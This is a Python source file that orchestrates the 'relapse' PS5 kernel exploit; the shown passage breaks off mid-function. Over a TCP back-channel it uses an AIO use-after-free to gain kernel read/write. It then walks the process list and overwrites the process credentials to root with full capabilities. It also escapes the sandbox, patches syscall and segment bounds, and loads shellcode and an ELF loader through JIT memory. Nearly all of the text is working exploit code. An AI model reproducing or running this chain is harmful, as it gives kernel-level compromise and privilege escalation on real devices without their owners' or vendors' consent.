"""Relapse kernel exploit orchestrator.

Drives the multi-stage relapse exploit over a TCP back-channel.
Stage ROP chain builders are in relapse_stages.py (RelapseStageMixin).

Flow:
  1. Park AIO workers, claim pending requests
  2. Race: churn + UAF + churn + spray → arm OID A, steer, arm OID B
  3. Slow R/W via sysctl window + OID C high-writer
  4. Allproc walk → find proc → escalate privileges
  5. kexp.py: load elfldr via JIT shm, call entry → bootstrap.elf
  6. Cleanup: cancel AIO, close fds, exit thread
"""
import struct
import time
import os
import hashlib
from rop import (
    Rop, wrap, N_OFF_CONN_FD,
    PROC_P_UCRED, PROC_P_FD, PROC_P_PID, PROC_P_DYNLIB, PROC_P_VMSPACE,
    UCRED_CR_UID, UCRED_CR_RUID, UCRED_CR_SVUID, UCRED_CR_NGROUPS,
    UCRED_CR_RGID, UCRED_CR_SVGID,
    UCRED_CR_SCECAPS0, UCRED_CR_SCECAPS1,
    UCRED_CR_PRISON,
    JB_ATTR,
)
from chains.relapse_stages import RelapseStageMixin

from chains.relapse_offsets import RELAPSE_OFFSETS

POST_RETURN_REPAIR_SHA256 = '7399f735f4ccb13e87c42ed2bb226262232b06111f27466269c1abd110ec3045'
POST_RETURN_REPAIR_OFFSET = 0x2000

# Largest wrapped stage is currently 0x5F50; 0x7000 keeps headroom while
# fitting inside the 0xC000 gap between relocated CHAIN_A and CHAIN_B.
_RELOAD_SIZE = 0x7000


def _pack_post_return_repair_args(read_ptr, write_ptr, fds,
                                  segment_addr_field, original_addr,
                                  segment_size_field, original_size):
    """Flat argument block for the crossed-pipe repair function."""
    if len(fds) != 4:
        raise ValueError('need master and victim read/write fds')
    return struct.pack('<QQ4i4QiI2Q', read_ptr, write_ptr, *fds,
                       segment_addr_field, original_addr,
                       segment_size_field, original_size,
                       -1, 0, 0, 0)


def _segment_valid_for_kstuff(addr, size):
    """Match kstuff-ng's SceShellCore text-segment bounds check."""
    return (0x10000 <= addr < 0x800000000000
            and 6 <= size < 0x800000000000 - addr)


def _recv_exact(conn, n, timeout=45):
    conn.settimeout(timeout)
    buf = b''
    while len(buf) < n:
        chunk = conn.recv(n - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def _u32(data, off=0):
    return struct.unpack_from('<I', data, off)[0]


def _u64(data, off=0):
    return struct.unpack_from('<Q', data, off)[0]



class RelapseOrchestrator(RelapseStageMixin):
    """Drives the multi-stage relapse exploit over TCP."""

    def __init__(self, conn, N, LC, LK_base, kernel_base, fw, ko,
                 buf_data_off=None):
        self.conn = conn
        self.N = N
        self.LC = LC
        self.LK = LK_base
        self.kbase = kernel_base
        self.fw = fw
        self.ko = ko

        ro = RELAPSE_OFFSETS.get(fw.version)
        if ro is None:
            raise ValueError(f'No relapse offsets for firmware {fw.version}')
        self.ro = ro

        buf_off = buf_data_off if buf_data_off is not None else self.fw.sn['buf_recv']
        self.BUF = N + buf_off
        self.CONN_FD_LOC = self.N + N_OFF_CONN_FD
        self.SCRATCH = self.BUF + 0x2000
        self.CHAIN_A = N + buf_off + 0x7E90
        self.CHAIN_B = N + buf_off + 0x41E90
        self._next_dest = 'B'

    def kaddr(self, rva):
        return self.kbase + rva

    def _cur_dest(self):
        return self.CHAIN_B if self._next_dest == 'B' else self.CHAIN_A

    def _other_dest(self):
        return self.CHAIN_A if self._next_dest == 'B' else self.CHAIN_B

    RELOAD_SIZE = _RELOAD_SIZE

    def _send_chain(self, chain_bytes, read_marker=None):
        dest = self._cur_dest()
        payload = wrap(chain_bytes, dest)
        if len(payload) > self.RELOAD_SIZE:
            raise ValueError(f'chain too large: {len(payload):#x} > {self.RELOAD_SIZE:#x}')
        payload = payload.ljust(self.RELOAD_SIZE, b'\x00')
        import socket as _sock
        try:
            self.conn.setsockopt(_sock.IPPROTO_TCP, _sock.TCP_NODELAY, 1)
        except Exception:
            pass
        if self.diag:
            print(f'[relapse] SEND {len(chain_bytes)}B -> {dest:#x} (fd_slot={self.CONN_FD_LOC:#x})')
        self.conn.sendall(payload)
        self._next_dest = 'A' if self._next_dest == 'B' else 'B'
        do_read = read_marker if read_marker is not None else self.diag
        if do_read:
            tag = _recv_exact(self.conn, 8, timeout=4)
            if len(tag) == 8:
                print(f'[PS5] stage marker {tag!r}')
            else:
                print(f'[PS5] NO stage marker ({len(tag)}B) — chain did not reach entry')

    def _new_rop(self, base_off=0x50):
        dest = self._cur_dest()
        return Rop(self.N, self.LC, self.LK, dest + base_off, fw=self.fw,
                   conn_fd_loc=self.CONN_FD_LOC)

    def _reload_dest(self):
        return self._other_dest()

    def _park_current_chain(self):
        r = self._new_rop()
        if self.diag:
            r.notif_tcp_later(b'S:PARK! ')
        r.halt()
        self._send_chain(r.build(auto_ending=False))

    def _abort_relocation(self, reason):
        """Park the hijacked thread in the original chain if mmap fails."""
        try:
            self.conn.sendall(struct.pack('<Q', self.CHAIN_A))
            self._park_current_chain()
        except OSError:
            # A closed connection leaves no safe way to supply a new chain.
            pass
        raise RuntimeError(reason)

    def _relocate_workarea(self):
        """Move Relapse's ROP work area out of libSceNet's managed pool."""
        if self._next_dest != 'B':
            raise RuntimeError('work-area relocation must be the first stage')

        size = 0x20000
        self._send_chain(self.stage_relocate_workarea(size))
        if self.diag:
            cp = _recv_exact(self.conn, 8, timeout=4)
            print(f'[PS5] checkpoint {cp!r}')
        reply = _recv_exact(self.conn, 8)
        if len(reply) != 8:
            self._abort_relocation(f'work-area mmap returned {len(reply)} bytes')

        base = _u64(reply)
        valid = (0x10000 <= base < (1 << 47) - size
                 and base % 0x4000 == 0)
        if not valid:
            self._abort_relocation(f'work-area mmap failed/invalid: {base:#x}')
        if self.diag:
            cp = _recv_exact(self.conn, 8, timeout=4)
            print(f'[PS5] checkpoint {cp!r}')
        selected = base + 0x4000
        self.conn.sendall(struct.pack('<Q', selected))
        if self.diag:
            for _ in range(3):
                cp = _recv_exact(self.conn, 8, timeout=4)
                print(f'[PS5] checkpoint {cp!r}')

        self.SCRATCH = base + 0x1000
        self.CHAIN_A = selected
        self.CHAIN_B = base + 0x10000
        print(f'[relapse] Work area mapped at {base:#x}: '
              f'scratch={self.SCRATCH:#x} '
              f'chain_a={self.CHAIN_A:#x} chain_b={self.CHAIN_B:#x}')

        if self.diag:
            self._diag_net_state()

        # The first relocated chain still uses the original fd slot, then
        # copies that 8-byte value into the private mapping for later stages.
        new_fd_loc = base + 0x3000
        self._send_chain(self.stage_copy_conn_fd(new_fd_loc))
        ack = _recv_exact(self.conn, 8)
        if len(ack) != 8 or not (2 < _u64(ack) < 0x100000):
            try:
                self._park_current_chain()
            except OSError:
                pass
            raise RuntimeError(f'copied TCP fd invalid: {ack.hex()}')
        self.CONN_FD_LOC = new_fd_loc
        print(f'[relapse] TCP fd copied to {new_fd_loc:#x} '
              f'(fd={_u64(ack)})')

    def _diag_net_state(self):
        """Live libSceNet memory dump over TCP for diagnostics."""
        sn = self.fw.sn
        N = self.N
        regions = [
            ('conn_fd_safe', N + N_OFF_CONN_FD,       0x10),
            ('conn_fd_pool', self.BUF + 0x1000, 0x10),
            ('buf_hdr',      N + sn['buf_hdr'],       0x40),
            ('data_start',   N + sn['data_start'],    0x20),
            ('timer_mgr',    N + sn['timer_mgr'],     0x40),
            ('tmr+0x3A0',    N + sn['timer_mgr'] + 0x3A0, 0x40),
            ('session_head', N + sn['session_head'],  0x40),
            ('got_memset',   N + sn['got_memset'],    0x20),
            ('payload_hdr',  self.BUF + 0x40000, 0x40),
            ('bss_50000',    N + 0x50000,             0x40),
        ]
        r = self._new_rop()
        r.notif_tcp_later(b'DIAG    ')
        r.align()
        marker = r.notif_slot()
        for name, addr, size in regions:
            r.tcp_send_addr(addr, size)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        msg = r.place(b'RELAPSE DIAG\x00')
        r.set(marker, r.addr(msg))
        print('[relapse] Stage: diag_net_state (TCP dump)')
        self._send_chain(r.build(auto_ending=False), read_marker=False)
        cp = _recv_exact(self.conn, 8, timeout=4)
        print(f'[PS5] checkpoint {cp!r}')
        tag = _recv_exact(self.conn, 8, timeout=4)
        print(f'[PS5] stage marker {tag!r}')
        for name, addr, size in regions:
            b = _recv_exact(self.conn, size, timeout=5)
            if len(b) != size:
                print(f'[diag] {name} short read ({len(b)}B)')
                break
            words = ' '.join('%016x' % _u64(b, i) for i in range(0, size, 8))
            print(f'[diag] {name:<13} @{addr:#x}: {words}')

    # ═══════════════════════════════════════════════════════════════
    # Orchestrator
    # ═══════════════════════════════════════════════════════════════

    def run(self, diag=False, smoketest=False):
        self.diag = diag
        print(f'\n{"="*64}')
        print(f'  RELAPSE: AIO multi-wait mode-0 UAF → kernel R/W')
        print(f'  FW {self.fw.version} | kbase=0x{self.kbase:x}')
        if diag:
            print(f'  DIAG MODE: TCP checkpoint markers enabled')
        print(f'{"="*64}\n')

        try:
            self._relocate_workarea()
            if smoketest:
                return self._run_diag()
            return self._run_exploit()
        except Exception as e:
            print(f'\n[-] Exploit error: {e}')
            import traceback; traceback.print_exc()
            try:
                self._send_chain(self.stage_done('CLEANUP', halt=True))
            except Exception:
                pass
            return False

    def _run_exploit(self):
        conn = self.conn
        ro = self.ro
        _t0 = time.time()
        def _phase(name):
            nonlocal _t0
            now = time.time()
            print(f'  [{now - _t0:.2f}s] {name}')
            _t0 = now

        # ── Load payload files ──
        base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        payload_path = os.path.join(base_dir, 'external/elfldr-ps5.elf')
        elfldr_bin = open(payload_path, 'rb').read()
        post_esc_bin = open(os.path.join(base_dir, 'external/post_esc_nkexp.bin'), 'rb').read()
        repair_bin = open(os.path.join(base_dir,
                                       'external/post_return_repair.bin'), 'rb').read()
        if hashlib.sha256(repair_bin).hexdigest() != POST_RETURN_REPAIR_SHA256:
            raise RuntimeError('post-return repair shellcode checksum changed')
        sc_min_pages = max(0x4000, (len(post_esc_bin) + POST_RETURN_REPAIR_OFFSET + 0xFFF) & ~0xFFF)
        if len(post_esc_bin) >= POST_RETURN_REPAIR_OFFSET or \
                POST_RETURN_REPAIR_OFFSET + len(repair_bin) > sc_min_pages:
            raise RuntimeError('repair shellcode overlaps post_esc or JIT mapping')

        # ── Park AIO workers ──
        aio_fds = []
        n_workers = 2
        chain = self.stage_park_workers(0, n_per_batch=n_workers)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        park_pair = _recv_exact(conn, 8)
        aio_fds.extend([_u32(park_pair, 0), _u32(park_pair, 4)])
        print(f'  Workers parked ({n_workers})')
        _phase('park_workers')

        # ━━ Wobkot-style UAF (replaces race-based arm_oid) ━━
        if not self._make_karw_wobkot():
            self._send_chain(self.stage_done('WOBKOT UAF FAIL', halt=True))
            return False
        _phase('wobkot_karw')

        cleanup_ids = getattr(self, '_wobkot_uaf_ids', [])
        valid_aio_fds = sorted(set(fd for fd in aio_fds if 0 < fd < 0x10000))

        # ── Prepare OID C (high-writer) ──
        oid_c_kind_addr = self.kbase + ro['oid_c']['kind']
        oid_c_arg1_addr = self.kbase + ro['oid_c']['arg1']
        oid_b_arg1_hi_addr = self.kbase + ro['oid_b']['arg1'] + 4

        oid_c_enabled_addr = oid_c_kind_addr - 0x1C + 0x58
        print(f'\n[*] Preparing OID C (high-writer)...')
        print(f'    oid_c_enabled=0x{oid_c_enabled_addr:x}')
        chain = self.stage_kwrite32_batch([
            (oid_c_kind_addr, ro['oid_writable_kind']),
            (oid_c_enabled_addr, 1),
            (oid_c_arg1_addr, oid_b_arg1_hi_addr & 0xFFFFFFFF),
            (oid_c_arg1_addr + 4, (oid_b_arg1_hi_addr >> 32) & 0xFFFFFFFF),
        ])
        self._send_chain(chain); _recv_exact(conn, 1)
        print(f'  OID C → 0x{oid_b_arg1_hi_addr:x}')
        _phase('oid_c_prep')

        # ── Helpers using OID C for unrestricted range switching ──
        window_high = [0xFFFFFFFF]

        def set_window_high(hi):
            if hi == window_high[0]:
                return
            chain = self.stage_kwrite32_oidc(hi)
            self._send_chain(chain)
            _recv_exact(conn, 1)
            window_high[0] = hi

        def kwrite32(addr, val):
            set_window_high((addr >> 32) & 0xFFFFFFFF)
            chain = self.stage_kwrite32(addr, val)
            self._send_chain(chain)
            _recv_exact(conn, 1)

        def kread32_batch(addrs):
            set_window_high((addrs[0] >> 32) & 0xFFFFFFFF)
            chain = self.stage_kread_batch(addrs)
            self._send_chain(chain)
            data = _recv_exact(conn, len(addrs) * 8)
            return [_u32(data, i * 8) for i in range(len(addrs))]

        def kread64(addr):
            vals = kread32_batch([addr, addr + 4])
            return vals[0] | (vals[1] << 32)

        def kread64_batch(addrs):
            flat = []
            for a in addrs:
                flat.extend([a, a + 4])
            vals = kread32_batch(flat)
            return [vals[i*2] | (vals[i*2+1] << 32) for i in range(len(addrs))]

        # Expose kernel R/W as methods for kexp.py
        self.kwrite32 = kwrite32
        self.kread32_batch = kread32_batch
        self.kread64 = kread64
        self.kread64_batch = kread64_batch

        # ── Save OID values + read kernel globals in one batch ──
        oid_c_arg1_addr = self.kbase + ro['oid_c']['arg1']
        allproc_sym = self.kbase + self.ko['allproc']
        bulk = kread32_batch([
            self.kbase + ro['oid_a']['arg1'],      # [0]
            self.kbase + ro['oid_a']['arg1'] + 4,   # [1]
            self.kbase + ro['oid_b']['arg1'],        # [2]
            self.kbase + ro['oid_b']['arg1'] + 4,    # [3]
            oid_c_arg1_addr,                         # [4]
            oid_c_arg1_addr + 4,                     # [5]
            allproc_sym, allproc_sym + 4,            # [6,7]
        ])
        saved_oid_a_arg1 = [bulk[0], bulk[1]]
        saved_oid_b_arg1 = [bulk[2], bulk[3]]
        saved_oid_c_arg1 = [bulk[4], bulk[5]]
        allproc_head = bulk[6] | (bulk[7] << 32)
        _phase('oid_saves+globals')
        print(f'  allproc: 0x{allproc_head:x}')

        # ── Find our process ──
        print(f'[*] Finding SceShellCore process...')
        r_gp = self._new_rop()
        if self.diag:
            r_gp.notif_tcp_later(b'S:GETPID')
        r_gp.align()
        r_gp.call_lk('getpid')
        r_gp.pop_rdi(self.SCRATCH + 0x1F00); r_gp.store()
        bs = r_gp.tcp_send(8)
        r_gp.set(bs, self.SCRATCH + 0x1F00)
        r_gp.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                          conn_fd_loc=self.CONN_FD_LOC)
        self._send_chain(r_gp.build(auto_ending=False))
        pid_data = _recv_exact(conn, 8)
        our_pid = _u32(pid_data, 0)
        print(f'  PID: {our_pid}')

        proc = allproc_head
        found_proc = None
        for hop in range(200):
            vals = kread32_batch([
                proc + PROC_P_PID,
                proc, proc + 4,
            ])
            if vals[0] == our_pid:
                found_proc = proc
                break
            next_proc = vals[1] | (vals[2] << 32)
            if next_proc == 0 or next_proc == allproc_head:
                break
            proc = next_proc

        if not found_proc:
            self._send_chain(self.stage_done('PROC NOT FOUND', halt=True))
            return False
        print(f'[+] Found proc at 0x{found_proc:x} ({hop+1} hops)')

        fields = kread64_batch([
            found_proc + PROC_P_UCRED,
            found_proc + PROC_P_FD,
            found_proc + PROC_P_DYNLIB,
        ])
        ucred, fd_ptr, dynlib = fields[0], fields[1], fields[2]
        rootvnode = kread64(fd_ptr + ro['filedesc']['rdir'])
        _phase('allproc_walk')
        print(f'  ucred=0x{ucred:x} fd=0x{fd_ptr:x}')
        print(f'  rootvnode=0x{rootvnode:x}')

        # ── Escalate privileges (batched writes) ──
        print(f'\n[*] Escalating privileges...')

        def kwrite32_batch(writes):
            """Batch multiple kwrite32 into one chain. All addrs must share high 32 bits."""
            set_window_high((writes[0][0] >> 32) & 0xFFFFFFFF)
            chain = self.stage_kwrite32_batch(writes)
            self._send_chain(chain)
            _recv_exact(conn, 1)

        # Read ucred fields (save originals for restore after kexp)
        ucred_reads = kread32_batch([
            ucred + UCRED_CR_UID,
            ucred + UCRED_CR_RUID,
            ucred + UCRED_CR_SVUID,
            ucred + UCRED_CR_NGROUPS,
            ucred + UCRED_CR_RGID,
            ucred + UCRED_CR_SVGID,
            ucred + UCRED_CR_SCECAPS0, ucred + UCRED_CR_SCECAPS0 + 4,
            ucred + UCRED_CR_SCECAPS1, ucred + UCRED_CR_SCECAPS1 + 4,
            ucred + UCRED_CR_PRISON, ucred + UCRED_CR_PRISON + 4,
            ucred + 0x80])
        orig_ucred = ucred_reads  # save for restoration
        prison0 = ucred_reads[10] | (ucred_reads[11] << 32)
        new_attrs = (ucred_reads[12] & 0x00FFFFFF) | (JB_ATTR << 24)
        dynlib_eboot = kread64(dynlib + ro['dynlib']['eboot'])
        eboot_segs = kread64(dynlib_eboot + ro['dynlib']['segments'])
        dl = ro['dynlib']
        orig_seg_addr, orig_seg_size = kread64_batch([
            eboot_segs + dl['seg_addr'], eboot_segs + dl['seg_size'],
        ])
        print(f'  ShellCore original segment0: '
              f'addr=0x{orig_seg_addr:x} size=0x{orig_seg_size:x}')
        if not _segment_valid_for_kstuff(orig_seg_addr, orig_seg_size):
            print('[!] ShellCore segment0 is already invalid for kstuff; '
                  'reboot PS5 before another attempt.')
            self._send_chain(self.stage_done('INVALID STOCK SHELLCORE SEGMENT',
                                             halt=True))
            return False

        # Batch 1: all ucred writes (UIDs + prison + caps + attrs)
        ucred_writes = [
            (ucred + UCRED_CR_UID, 0),
            (ucred + UCRED_CR_RUID, 0),
            (ucred + UCRED_CR_SVUID, 0),
            (ucred + UCRED_CR_NGROUPS, 1),
            (ucred + UCRED_CR_RGID, 0),
            (ucred + UCRED_CR_SVGID, 0),
            (ucred + UCRED_CR_SCECAPS0, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS0 + 4, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1 + 4, 0xFFFFFFFF),
            (ucred + 0x80, new_attrs),
        ]
        if prison0 is not None:
            ucred_writes.append((ucred + UCRED_CR_PRISON, prison0 & 0xFFFFFFFF))
            ucred_writes.append((ucred + UCRED_CR_PRISON + 4, (prison0 >> 32) & 0xFFFFFFFF))
        kwrite32_batch(ucred_writes)
        print(f'  UIDs + prison + caps + attrs')

        # Batch 3: filesystem roots
        fd_writes = [
            (fd_ptr + ro['filedesc']['cdir'], rootvnode & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['cdir'] + 4, (rootvnode >> 32) & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['rdir'], rootvnode & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['rdir'] + 4, (rootvnode >> 32) & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['jdir'], 0),
            (fd_ptr + ro['filedesc']['jdir'] + 4, 0),
        ]
        kwrite32_batch(fd_writes)
        print(f'  Filesystem roots set')

        # Batch 4: dynlib syscall range + status
        dynlib_writes = [
            (dynlib + dl['syscall_start'], 0),
            (dynlib + dl['syscall_start'] + 4, 0),
            (dynlib + dl['syscall_end'], 0xFFFFFFFF),
            (dynlib + dl['syscall_end'] + 4, 0xFFFFFFFF),
            (dynlib + dl['status'], 0),
        ]
        kwrite32_batch(dynlib_writes)

        # Batch 5: eboot segments
        seg_writes = [
            (eboot_segs + dl['seg_addr'], 0),
            (eboot_segs + dl['seg_addr'] + 4, 0),
            (eboot_segs + dl['seg_size'], 0xFFFFFFFF),
            (eboot_segs + dl['seg_size'] + 4, 0xFFFFFFFF),
        ]
        kwrite32_batch(seg_writes)
        print(f'  Dynlib + eboot patched')
        print(f'[+] Privilege escalation complete!')
        _phase('priv_esc')

        # ── Post-escalation mega shellcode: cleanup + direct elfldr load ──
        # Pre-loads elfldr into staging memory, then one shellcode call does
        # pipes, crossing, fhold, waiter cleanup, ELF loading (JIT+reloc),
        # IPv6 socket R/W setup, elfldr launch, OID restore, ucred restore.
        PAGE_SIZE = 0x4000
        allproc_addr = self.kbase + self.ko['allproc']
        LK_OFFSETS = self.fw.lk

        print(f'\n[*] Loading shellcode + binaries...')
        post_esc_entry_off = 0x1B0

        # JIT + mmap for shellcode
        sc_pages = max(PAGE_SIZE, (len(post_esc_bin) + POST_RETURN_REPAIR_OFFSET + 0xFFF) & ~0xFFF)
        chain = self.stage_jitshm_create(sc_pages)
        self._send_chain(chain)
        sc_fd = struct.unpack_from('<q', _recv_exact(conn, 8), 0)[0]
        if sc_fd < 0:
            self._send_chain(self.stage_done('POST_ESC JITSHM FAIL', halt=True))
            return False

        chain = self.stage_mmap_fd(sc_pages, sc_fd)
        self._send_chain(chain)
        sc_base = _u64(_recv_exact(conn, 8))
        if sc_base == 0 or sc_base == 0xFFFFFFFFFFFFFFFF:
            self._send_chain(self.stage_done('POST_ESC MMAP FAIL', halt=True))
            return False

        # Send shellcode binary
        chain = self.stage_recv_into(sc_base, (len(post_esc_bin) + 0xF) & ~0xF)
        self._send_chain(chain)
        time.sleep(0.005)
        conn.sendall(post_esc_bin.ljust((len(post_esc_bin) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        # Pre-load elfldr.elf into RW staging mmap (shellcode parses it)
        staging_pages = (len(elfldr_bin) + PAGE_SIZE - 1) & ~(PAGE_SIZE - 1)
        chain = self.stage_mmap_fd(staging_pages, 0xFFFFFFFF, prot=3, flags=0x1002)
        self._send_chain(chain)
        elfldr_staging = _u64(_recv_exact(conn, 8))

        chain = self.stage_recv_into(elfldr_staging, staging_pages)
        self._send_chain(chain)
        time.sleep(0.005)
        conn.sendall(elfldr_bin.ljust(staging_pages, b'\x00'))
        _recv_exact(conn, 4)

        print(f'  sc=0x{sc_base:x} staging=0x{elfldr_staging:x}')
        _phase('load_binaries')

        # Resolve numeric MIBs from OID structs
        oid_b_kind = self.kbase + ro['oid_b']['kind']
        oid_b_arg1 = self.kbase + ro['oid_b']['arg1']
        oid_a_kind = self.kbase + ro['oid_a']['kind']
        oid_a_arg1 = self.kbase + ro['oid_a']['arg1']
        cpus_oid = self.kbase + ro['oid_a']['kind'] - 0x1C
        maxcpus_oid = self.kbase + ro['oid_b']['kind'] - 0x1C

        mib_vals = kread32_batch([
            cpus_oid + 0x18,     # cpus oid_number
            maxcpus_oid + 0x18,  # maxcpus oid_number
            cpus_oid + 0x08, cpus_oid + 0x0C,  # smp parent ptr
        ])
        cpus_num = mib_vals[0]
        maxcpus_num = mib_vals[1]
        smp_oid = mib_vals[2] | (mib_vals[3] << 32)
        smp_num = kread32_batch([smp_oid + 0x18])[0]

        mib_cpus = [1, smp_num, cpus_num, 0]
        mib_maxcpus = [1, smp_num, maxcpus_num, 0]
        mib_oidc = list(ro['oid_c']['mib'])
        mib_oidc_len = len(mib_oidc)

        S = self.SCRATCH
        ARGS_ADDR = S + 0x0300

        # Pack mega3 args struct
        args = bytearray()
        args += struct.pack('<Q', self.LK + LK_OFFSETS['sysctl'])       # +0x00
        args += struct.pack('<Q', self.LK + LK_OFFSETS['pipe2'])        # +0x08
        args += struct.pack('<Q', self.LK + LK_OFFSETS['close'])        # +0x10
        args += struct.pack('<Q', self.LK + LK_OFFSETS['aio_multi_cancel'])  # +0x18
        args += struct.pack('<4i', *mib_cpus[:4])                       # +0x20
        args += struct.pack('<4i', *mib_maxcpus[:4])                    # +0x30
        oidc_padded = list(mib_oidc) + [0]*(4-len(mib_oidc))
        args += struct.pack('<4i', *oidc_padded[:4])                    # +0x40
        args += struct.pack('<IIII', 3, 3, mib_oidc_len, 0)            # +0x50
        args += struct.pack('<QQ', fd_ptr, found_proc)                  # +0x60
        args += struct.pack('<II', ro['proc_aio_info'], ro['aio_group']['waiters'])  # +0x70
        args += struct.pack('<II', ro['oid_original_kind'], 0)            # +0x78: okind, pad
        args += struct.pack('<QQ', oid_c_kind_addr, oid_c_arg1_addr)    # +0x80
        args += struct.pack('<II', saved_oid_c_arg1[0], saved_oid_c_arg1[1])  # +0x90
        args += struct.pack('<QQ', oid_b_kind, oid_b_arg1)              # +0x98
        args += struct.pack('<II', saved_oid_b_arg1[0], saved_oid_b_arg1[1])  # +0xA8
        args += struct.pack('<QQ', oid_a_kind, oid_a_arg1)              # +0xB0
        args += struct.pack('<II', saved_oid_a_arg1[0], saved_oid_a_arg1[1])  # +0xC0
        args += struct.pack('<II', len(cleanup_ids), len(valid_aio_fds))  # +0xC8
        # +0xD0: fn_memcpy
        args += struct.pack('<Q', self.N + self.fw.sn['plt_memcpy'])
        # +0xD8: elfldr_staging (raw ELF bytes in RW mmap)
        args += struct.pack('<Q', elfldr_staging)
        # +0xE0: elfldr_size (u32) + pad (u32)
        args += struct.pack('<II', len(elfldr_bin), 0)
        # +0xE8: fn_jitshm_create, +0xF0: fn_mmap
        args += struct.pack('<Q', self.LK + LK_OFFSETS['jitshm_create'])
        args += struct.pack('<Q', self.LK + LK_OFFSETS['mmap'])
        # +0xF8: kernel_data_base
        kernel_data_base = self.kbase + self.ko['kdata_delta']
        args += struct.pack('<Q', kernel_data_base)
        # +0x100: fn_dlsym (sceKernelDlsym in libkernel)
        args += struct.pack('<Q', self.LK + LK_OFFSETS['kernel_dlsym'])
        # +0x108: ucred address for restore
        args += struct.pack('<Q', ucred)
        # +0x110: original ucred values (13 × u32 + 1 pad = 56B → +0x148)
        for v in orig_ucred:
            args += struct.pack('<I', v)
        args += struct.pack('<I', 0)  # pad to +0x148
        # +0x148: fn_lk_socket, +0x150: fn_lk_setsockopt
        args += struct.pack('<Q', self.LK + LK_OFFSETS['socket'])
        args += struct.pack('<Q', self.LK + LK_OFFSETS['setsockopt'])
        # +0x158: fn_pthread_create, +0x160: fn_pthread_join
        args += struct.pack('<Q', self.N + self.fw.sn['plt_pthread_create'])
        args += struct.pack('<Q', self.N + self.fw.sn['plt_pthread_join'])
        # +0x168: cleanup_ids[]
        for cid in cleanup_ids:
            args += struct.pack('<I', cid)
        for fd in valid_aio_fds:
            args += struct.pack('<I', fd)
        args += b'\x00' * 0x38  # output struct

        chain = self.stage_recv_into(ARGS_ADDR, (len(args) + 0xF) & ~0xF)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(bytes(args).ljust((len(args) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        SC_STACK = 0x10000
        chain = self.stage_mmap_fd(SC_STACK, 0xFFFFFFFF, prot=3, flags=0x1002)
        self._send_chain(chain)
        sc_stack_top = _u64(_recv_exact(conn, 8)) + SC_STACK

        result_abs_off = 0x168 + len(cleanup_ids) * 4 + len(valid_aio_fds) * 4
        _phase('send_args')

        # Pre-flight: write tiny stub (xor eax,eax; ret) at sc_base+0 and call it
        # If this crashes, the JIT mapping or pivot is broken
        print(f'[*] Pre-flight stub test...')
        stub = b'\x31\xC0\xC3'  # xor eax,eax; ret
        chain = self.stage_recv_into(sc_base, 16)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(stub.ljust(16, b'\x90'))
        _recv_exact(conn, 4)
        # Call stub: entry=sc_base, result from scratch (4 bytes)
        chain = self.stage_call_shellcode(
            sc_base, ARGS_ADDR,
            result_offset=0, result_size=4,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        stub_result = _recv_exact(conn, 4, timeout=5)
        stub_rv = struct.unpack_from('<i', stub_result, 0)[0]
        print(f'  stub returned: {stub_rv} (expect 0)')

        # Re-send real shellcode (stub overwrote first 16 bytes)
        chain = self.stage_recv_into(sc_base, (len(post_esc_bin) + 0xF) & ~0xF)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(post_esc_bin.ljust((len(post_esc_bin) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        print(f'[*] Running mega shellcode (cleanup + elfldr load + launch)...')
        time.sleep(0.05)
        chain = self.stage_call_shellcode(
            sc_base + post_esc_entry_off, ARGS_ADDR,
            result_offset=result_abs_off, result_size=0x38,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        result_data = _recv_exact(conn, 0x38, timeout=120)

        master_rd = struct.unpack_from('<i', result_data, 0x00)[0]
        master_wr = struct.unpack_from('<i', result_data, 0x04)[0]
        victim_rd = struct.unpack_from('<i', result_data, 0x08)[0]
        victim_wr = struct.unpack_from('<i', result_data, 0x0C)[0]
        sc_mfd = _u64(result_data, 0x10)
        sc_vfd = _u64(result_data, 0x18)
        sc_zeroed = struct.unpack_from('<i', result_data, 0x20)[0]
        sc_aio_rv = struct.unpack_from('<i', result_data, 0x24)[0]
        sc_closed = struct.unpack_from('<i', result_data, 0x28)[0]
        sc_elfldr_rv = struct.unpack_from('<i', result_data, 0x2C)[0]
        sc_status = struct.unpack_from('<i', result_data, 0x30)[0]

        print(f'  pipes: master=[{master_rd},{master_wr}] victim=[{victim_rd},{victim_wr}]')
        print(f'  crossing: m_fdata=0x{sc_mfd:x} v_fdata=0x{sc_vfd:x}')
        print(f'  waiters zeroed: {sc_zeroed}/{len(cleanup_ids)}')
        print(f'  AIO cancel rv={sc_aio_rv}, fds closed={sc_closed}')
        print(f'  elfldr rv={sc_elfldr_rv}, status={sc_status}')
        _phase('mega_shellcode')
        if sc_status != 0:
            self._send_chain(self.stage_done(f'MEGA SHELLCODE FAIL status={sc_status}', halt=True))
            return False

        # mega3 has returned with its sysctl OIDs restored. Its crossed pipe
        # pair remains open, so restore the ShellCore bounds before finishing.
        # Keep post_esc.bin unchanged.
        repair_code_len = (len(repair_bin) + 0xF) & ~0xF
        chain = self.stage_recv_into(sc_base + POST_RETURN_REPAIR_OFFSET,
                                     repair_code_len)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(repair_bin.ljust(repair_code_len, b'\x00'))
        _recv_exact(conn, 4)

        repair_args = _pack_post_return_repair_args(
            self.LK + LK_OFFSETS['read'], self.LK + LK_OFFSETS['write'],
            (master_rd, master_wr, victim_rd, victim_wr),
            eboot_segs + dl['seg_addr'], orig_seg_addr,
